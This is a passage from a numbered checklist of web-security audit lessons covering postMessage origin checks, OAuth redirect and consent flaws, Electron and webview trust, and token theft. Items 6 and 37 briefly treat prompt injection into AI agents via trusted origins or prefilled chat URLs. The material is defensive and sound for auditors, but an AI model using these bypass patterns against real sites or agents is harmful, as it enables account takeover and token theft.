4. **flag-gated-fix-is-not-a-fix** — An origin check or sanitizer fix behind a feature flag only protects while the flag is on; record the flag state as part of the fix.
5. **wildcard-subdomain-trust** — Trusting `*.trusted.example` trusts every subdomain including ones hosting vulnerable third-party components; use one exact origin.
6. **prompt-as-privileged-channel** — An AI agent's prompt input must be authenticated as user-authored, not merely as arriving from a trusted origin.
7. **name-tag-is-not-identity** — `data.name`/`data.type` is a sender-written routing key, never an identity check; a handler that only checks the name is a public endpoint.
8. **targetorigin-does-not-authenticate-sender** — A correct `targetOrigin` on send is a delivery condition, not sender authentication; the receiver must still check `event.origin`/`event.source`.
9. **check-event-source-by-identity** — For iframe-embedded UI, compare `event.source` to the known iframe's `contentWindow` (identity), not just origin, when the action is privileged.
10. **registration-is-not-trust** — Successful OAuth Dynamic Client Registration proves only API reachability; it confers no trust — redirect, consent and scope checks must supply it.
11. **consent-must-be-bound-to-client** — An approval granted to application A must never authorize application B; bind consent records to the exact `client_id`.
12. **checked-value-must-equal-used-value-toctou** — In async postMessage token delivery, the checked destination and the destination actually used must be the same immutable value; a mutable shared destination re-read after an async gap is a TOCTOU.
13. **payload-origin-is-not-event-origin** — A string inside `event.data` claiming to be an origin is attacker-controlled; only browser-stamped `event.origin` is provenance.
14. **server-and-browser-must-parse-the-same-url** — Any discrepancy between server-side URL string matching and browser URL parsing (userinfo `@`, encoding, fragments) is a redirect/token-delivery bug; parse, then validate parsed components.
15. **silent-flow-amplifies-redirect-bugs** — Silent/hidden token-renewal modes remove the consent screen that might interrupt a redirect-bypass theft; they need their own boundary.
16. **predictable-correlator-plus-no-origin-check** — Popup/OAuth flows must correlate responses with cryptographically random nonces, not sequential counters; a predictable ID plus a missing origin check is a forgeable login.
17. **includes-is-not-equality** — Substring/prefix/suffix hostname checks (`includes`, `startsWith`, `endsWith` without a dot boundary) are bypassable by `trusted.example.attacker.com`; use exact equality or dot-bounded subdomain matching.
18. **dead-page-broadcast** — Retired/unlinked pages keep old postMessage sender behaviour; enumerate them (e.g. Wayback CDX) and audit their senders — `window.opener.postMessage(…, "*")` hands storage to whoever opened the page.
19. **window-name-as-window-reference** — `window.name` persists across cross-origin navigations, so `window.open(url, knownName)` can hand an attacker an opener/frames reference to a target window and its sandboxed iframes.
20. **wildcard-trusted-origin-set-includes-user-content** — A wildcard privileged-API origin set (`*.example.com`) that includes a forum/user-content subdomain hands privileged APIs to anyone who can post content there.
21. **postmessage-action-dispatch-with-raw-url** — A dispatched message action (e.g. `pushUrl`) that forwards its URL argument to a navigation sink is a `javascript:` XSS; validate the scheme and the action's arguments.
22. **trusted-origin-xss-voids-the-check** — An exact origin check is only as strong as the trusted origin's own XSS posture; handlers must still encode/validate message content (defence in depth).
23. **parentorigin-as-a-parameter-is-not-a-check** — If the expected origin is supplied in the URL by whoever frames the page, the check authenticates nothing.
24. **webview-messages-are-untrusted-input** — A webview is an untrusted renderer; its host must never dispatch privileged commands straight from a webview message, and must validate file-write targets.
25. **electron-xss-is-rce** — In Electron, renderer XSS severity is decided by `nodeIntegration`/`contextIsolation`/sandbox configuration, not by the XSS itself.
26. **postmessage-as-oracle** — A handler that answers messages can leak the data (e.g. a filesystem path) needed for the next exploit step; audit response messages as well as inbound ones.
27. **iframe-isolation-is-only-as-strong-as-its-message-check** — For wallet/key iframes, the postMessage origin check *is* the isolation boundary; a loose check is a key-theft bug.
28. **postmessage-is-broadcast-within-a-window** — Every listener in a window receives every message; tokens delivered by postMessage are visible to every third-party script/extension in the page — prefer addressed `MessageChannel` ports for secrets.
29. **integration-app-tokens-are-standing-credentials** — A vendor OAuth integration app authorized org-wide is a standing credential whose theft radius is every authorizing org; scope, expire and rotate it.
30. **undead-credentials** — Credentials for a pilot/integration that never shipped must be decommissioned when the pilot dies; "never deployed" is not "never active".
31. **oauth-authorization-can-be-proxied** — If an OAuth authorization/device-flow step can be completed inside an adversary-in-the-middle session, user approval is not a security boundary.
32. **target-origin-must-not-be-an-input** — A token-delivery page must post to a constant, server-registered origin; a target origin taken from a query parameter, message field or mutable variable is a token-theft primitive.
33. **prefix-match-is-not-origin-validation** — `origin.startsWith(trusted)` is bypassable by lookalike domains; re-audit handlers after a fix with prefix/lookalike variants (bypass reports are first-class patterns).
34. **extension-listeners-are-privileged-listeners** — A `postMessage`/`runtime.onMessage` handler in a browser extension runs with extension privileges; audit it with the same checklist as a web-page handler, and treat a no-PoC CVE as a pointer, not a fixture.
35. **oauth-plus-xss-chaining** — Audit XSS, redirect handling, code/PKCE/state/nonce, cookies, CSP, mobile flows and cross-window messaging together; reflected XSS on a page carrying auth material is an ATO.
36. **both-directions-wildcard** — Audit postMessage senders and receivers together; a channel wildcard in either direction (send `*` or no receive check) breaks the channel.
37. **prompt-injection-as-render-trigger** — A URL parameter that pre-fills/auto-submits an AI chat prompt turns a link into a render primitive for the preview iframe.
38. **oauth-token-verification-must-be-exact** — Token verification on the social-login path must be server-side and exact; shortcuts there are a standing ATO class (Salt Oh-Auth pointer; full read still needed).
